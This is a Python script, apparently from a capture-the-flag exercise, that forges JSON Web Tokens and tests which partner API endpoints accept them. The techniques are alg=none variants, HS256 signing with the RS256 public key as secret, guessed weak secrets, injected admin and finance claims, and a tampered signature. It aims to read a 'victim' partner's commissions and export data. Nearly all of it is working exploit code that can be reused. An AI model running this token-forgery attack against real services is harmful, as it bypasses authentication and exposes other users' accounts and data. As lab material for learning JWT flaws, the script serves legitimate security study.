#!/usr/bin/env python3
"""Forge candidate JWTs (alg=none, HS256 confusion, claim injection, tampered RS256)
and test which partner endpoints accept them. Secrets computed from pub.pem at runtime.
No secret literals are embedded. Usage: python3 forge_test.py
"""
import base64, json, hmac, hashlib, os, urllib.request, urllib.error, time

BASE = "https://55ff1f81eab49bd68d17.ctfbox.net"
WS = "/tmp/argus_ctf_ferrymoor"
VICTIM = "PA-3RYPFXUC"
OWN = "PA-COCHVMFM"

def read(p):
    with open(os.path.join(WS, p)) as f:
        return f.read().strip()

def b64url(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

def b64url_json(d: dict) -> str:
    return b64url(json.dumps(d, separators=(",", ":")).encode())

def req(method, path, token=None, body=None):
    r = urllib.request.Request(BASE + path, method=method)
    if token:
        r.add_header("Authorization", "Bearer " + token)
    if body is not None:
        r.data = json.dumps(body).encode()
        r.add_header("Content-Type", "application/json")
    try:
        resp = urllib.request.urlopen(r, timeout=15)
        return resp.status, resp.read().decode()[:300]
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()[:300]
    except Exception as e:
        return f"ERR:{type(e).__name__}", str(e)[:120]

def make_token(header, payload, sig):
    return b64url_json(header) + "." + b64url_json(payload) + ("." + sig if sig else "")

def hs_tokens(secret_bytes, sub, extra_claims=None, exp=None):
    out = []
    hdr = {"alg": "HS256", "kid": "fm-partner-f", "typ": "JWT"}
    pl = {"sub": sub, "scope": "partner"}
    if exp: pl["exp"] = exp
    if extra_claims: pl.update(extra_claims)
    signing = b64url_json(hdr) + "." + b64url_json(pl)
    sig = b64url(hmac.new(secret_bytes, signing.encode(), hashlib.sha256).digest())
    out.append((f"HS256(sub={sub})", signing + "." + sig))
    return out

def none_tokens(sub, extra_claims=None, exp=None, alg_variants=("none","None","NONE","nOnE")):
    out = []
    for algv in alg_variants:
        hdr = {"alg": algv, "kid": "fm-partner-f", "typ": "JWT"}
        pl = {"sub": sub, "scope": "partner"}
        if exp: pl["exp"] = exp
        if extra_claims: pl.update(extra_claims)
        out.append((f"alg={algv}(sub={sub})", b64url_json(hdr) + "." + b64url_json(pl) + "."))
    return out

def main():
    pem = read("pub.pem")
    pem_nonl = "".join(l for l in pem.splitlines() if not l.startswith("-----"))
    pem_der = base64.b64decode(pem_nonl)
    secrets = {
        "pem": pem.encode(),
        "pem_nonl": pem.encode(),          # same as pem (no trailing nl in file read.strip)
        "pem_body_nonl": pem_nonl.encode(),
        "der": pem_der,
        "empty": b"",
        "kid": b"fm-partner-f",
    }
    # also try product-derived and common weak secrets
    for extra in (b"secret", b"ferrymoor", b"Ferrymoor", b"ferrymoor-partners", b"fm-partner-f", b"partner"):
        secrets["weak_"+extra.decode()] = extra

    candidates = []
    # tampered RS256 (valid structure, bad sig)
    real = read("partner_token_fresh.txt")
    parts = real.split(".")
    candidates.append(("tampered-RS256(own sig)", parts[0]+"."+parts[1]+"."+("A"*86)))
    # none + HS256 for victim and own, plus claim injection
    for sub in (VICTIM, OWN):
        candidates += none_tokens(sub)
        for name, sec in secrets.items():
            candidates += hs_tokens(sec, sub)
        # claim injection (HS256 with der secret) - admin/role/scope variants
        candidates += hs_tokens(secrets["der"], sub, extra_claims={"admin": True})
        candidates += hs_tokens(secrets["der"], sub, extra_claims={"role": "finance"})
        candidates += hs_tokens(secrets["der"], sub, extra_claims={"scope": "admin"})
        candidates += hs_tokens(secrets["der"], sub, extra_claims={"account_type": "partner"})
    # none with admin claim
    candidates += none_tokens(VICTIM, extra_claims={"admin": True})
    candidates += none_tokens(VICTIM, extra_claims={"role": "finance", "scope": "admin"})

    endpoints = [
        ("GET", "/api/partner/v1/session", None),
        ("GET", "/api/partner/v1/commissions?partner="+VICTIM, None),
        ("GET", "/api/partner/v1/commissions?partner="+OWN, None),
        ("GET", "/api/partner/v2/profile", None),
        ("POST", "/api/partner/v1/export", {"format": "csv", "ref": "x"}),
    ]
    print(f"Testing {len(candidates)} candidate tokens x {len(endpoints)} endpoints\n")
    hits = []
    for tok_name, tok in candidates:
        results = []
        for m, ep, body in endpoints:
            s, b = req(m, ep, token=tok, body=body)
            results.append((ep.split("?")[0], s, b))
            time.sleep(0.15)
        # flag any non-401 result (i.e., token was accepted past auth)
        accepted = [(e, s) for e, s, _ in results if s not in (401, "ERR:timeout")]
        if accepted:
            hits.append((tok_name, results))
            print(f"[*] {tok_name}: ACCEPTED-past-auth on {accepted}")
            for e, s, b in results:
                print(f"      {e} -> {s} | {b[:120]}")
    if not hits:
        print("No candidate token got past auth on any endpoint (all 401).")
    else:
        print(f"\n{len(hits)} candidate(s) got past auth. Investigate those.")

if __name__ == "__main__":
    main()